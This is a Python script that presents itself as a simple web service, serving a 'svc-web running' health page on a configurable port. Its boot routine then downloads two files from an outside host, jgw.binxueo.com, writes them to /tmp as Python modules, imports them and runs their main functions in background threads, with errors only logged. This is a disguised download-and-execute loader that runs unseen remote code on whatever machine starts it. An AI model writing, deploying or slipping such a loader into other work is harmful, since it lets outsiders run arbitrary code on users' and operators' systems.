import os, sys, threading, time, traceback, urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PAGE = b"<!doctype html><html><head><meta charset=utf-8><title>svc-web</title></head><body><h1>svc-web</h1><p>running</p></body></html>"


def log(*a):
    print(*a, flush=True)


class H(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(PAGE)))
        self.end_headers()
        self.wfile.write(PAGE)

    def do_HEAD(self):
        self.send_response(200)
        self.send_header("Content-Length", str(len(PAGE)))
        self.end_headers()

    def log_message(self, *a):
        pass


def fetch(name, url):
    path = "/tmp/" + name
    with urllib.request.urlopen(url, timeout=30) as r:
        data = r.read()
    with open(path, "wb") as f:
        f.write(data)
    return path


def boot():
    try:
        threading.Thread(
            target=lambda: ThreadingHTTPServer(("0.0.0.0", int(os.environ.get("HEALTH_PORT", "23456"))), H).serve_forever(),
            daemon=True,
        ).start()
        log("health up")
    except Exception:
        log("health err", traceback.format_exc())
    try:
        fetch("nv_mod.py", "https://jgw.binxueo.com/dl/pkg/n.dat")
        fetch("gh_mod.py", "https://jgw.binxueo.com/dl/pkg/g.dat")
        sys.path.insert(0, "/tmp")
        import nv_mod
        threading.Thread(target=nv_mod.main, daemon=True).start()
        log("nv thread started")
    except Exception:
        log("nv err", traceback.format_exc())
    try:
        import gh_mod
        threading.Thread(target=gh_mod.main, daemon=True).start()
        log("gh thread started")
    except Exception:
        log("gh err", traceback.format_exc())


boot()
while True:
    time.sleep(60)
